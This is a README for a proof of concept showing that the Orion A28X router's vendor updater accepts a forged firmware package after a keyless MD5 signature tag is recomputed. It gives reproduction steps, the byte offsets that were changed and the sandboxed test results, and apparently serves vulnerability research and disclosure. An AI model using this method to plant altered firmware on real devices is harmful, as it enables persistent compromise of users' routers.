# B10-26 PoC — forged Orion A28X update package without any key

Shows that the vendor updater accepts a package whose U-Boot and rootfs images were altered once the
keyless MD5 of RPM signature tag 1004 is recomputed. No vendor binary is patched.

| file | purpose |
|---|---|
| `extract.sh <install.bin> <work>` | read-only unpack: 7z → cpio → `ubireader_extract_files` → `<work>/ubi/<image seq>/rootfs`; restores execute bits |
| `forge_pkg.py <install.bin> <out_dir>` | writes `forged.bin`, `forged_stalemd5.bin`, `badmagic.bin` (all 30,074,477 bytes) |
| `mkfake.sh <fake_dir> [boot_version]` | sysfs/procfs nodes the upgrader reads on hardware, as plain files for the jail |
| `run_l2.sh <rootfs> <pkgs> <pkg> <log> <fake_dir> [timeout]` | runs the vendor `/sbin/upgrade -f <pkg>` under static `qemu-mips` in a bubblewrap jail |
| `rpm_headers.py <install.bin>` | lists the RPM lead and both headers (big-endian layout) and recomputes tag 1004 / 269 |
| `mdis.py <libupgrade.so.1.1> <start> <end>` | capstone listing with GOT/string/symbol resolution |
| `evidence/` | captured outputs: `rpm_headers.txt`, `l2_summary.txt`, `l2/` (raw transcripts, vendor debug log, listings), `full_system_extract.txt` |

## Reproduce (server, unprivileged user)

```sh
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH     # 7z, cpio, ubireader_*, python3
FW='Orion-A28X_OS11.4(1)B72P0T1_12162415_install.bin'                      # sha256 7147a75b...6476bb
bash poc/extract.sh "$FW" <work>                                           # ~1 min
python3 -I poc/forge_pkg.py "$FW" <work>/pkgs                              # ~1 min, needs >= 100 MB free
bash poc/mkfake.sh <work>/fake
R=$(ls -d <work>/ubi/*/rootfs)
for p in stock forged forged_stalemd5 badmagic; do                          # copy the genuine file to <work>/pkgs/stock.bin first
  bash poc/run_l2.sh "$R" <work>/pkgs $p.bin <work>/l2/$p.txt <work>/fake
done
```

`<work>` must be a short path on a local/tmpfs-like filesystem if possible; the packages directory is
bind-mounted read-only at `/mnt/pkg` inside the jail. Each run takes about two seconds.

## Expected vendor output (`/sbin/upgrade`, device boot version 1.0.1.00000001)

| package | output |
|---|---|
| `stock.bin` | `Upgrade info [OK]` · `Boot version[1.0.1.00000001->1.0.2.3d88f750c2]` · `Reload system to take effect!` |
| `forged.bin` | identical to `stock.bin` |
| `forged_stalemd5.bin` | `Upgrade info [ERR]` · `Reason:Invalid package file(181)` · `Upgrade failure: Invalid package file(181)` |
| `badmagic.bin` | same error 181 |

The vendor debug log is written to `<fake_dir>/tmp/.debug_upgrade_log` (its presence enables it).

## What the forge changes

- `u-boot-nbs5700e.bin` @0xAE68: `"U-Boot "` banner → `B10-26-PoC`; `rootfs.ubi` @0x180000: 10 bytes → `B10-26-PoC`
  (both are flash targets of the package); `System.map-…` @0x1000: 0x400 NUL bytes (text file, not flashed) so the
  rebuilt gzip member cannot grow.
- The raw deflate stream is padded with empty blocks so the gzip member keeps its exact original length
  (30,071,841 bytes); `forged.bin` therefore differs from the genuine file only in the payload and in the 16 bytes
  of signature tag 1004 at file offset 0xC4. Main-header tag 1035 (per-file MD5 strings) is deliberately left stale.
- Without the fix the checksum is the stock MD5 (`forged_stalemd5.bin`); `badmagic.bin` only flips byte 0 of the lead.

## Jail properties

`bwrap` with user, PID, network, IPC and UTS namespaces; `/` is the vendor rootfs, read-only; `/tmp`, `/data`,
`/boot`, `/mnt`, `/sys`, `/proc` are private tmpfs with the fake nodes bind-mounted; the only host executable is the
static `qemu-mips` at `/mnt/qemu`; the environment is cleared and `PATH` points to a non-existent directory, so
the `system()` calls of the updater (`touch /tmp/.rg-upgrading`, `rm -rf /data/*`) cannot start a host binary.
The vendor kernel cannot boot on QEMU (Realtek platform), so this test runs the user-space updater only; the
flash devices do not exist in the jail and the kernel/rootfs components are reported `not support` for the
simulated identity, i.e. the run ends after the boot-component policy decision.
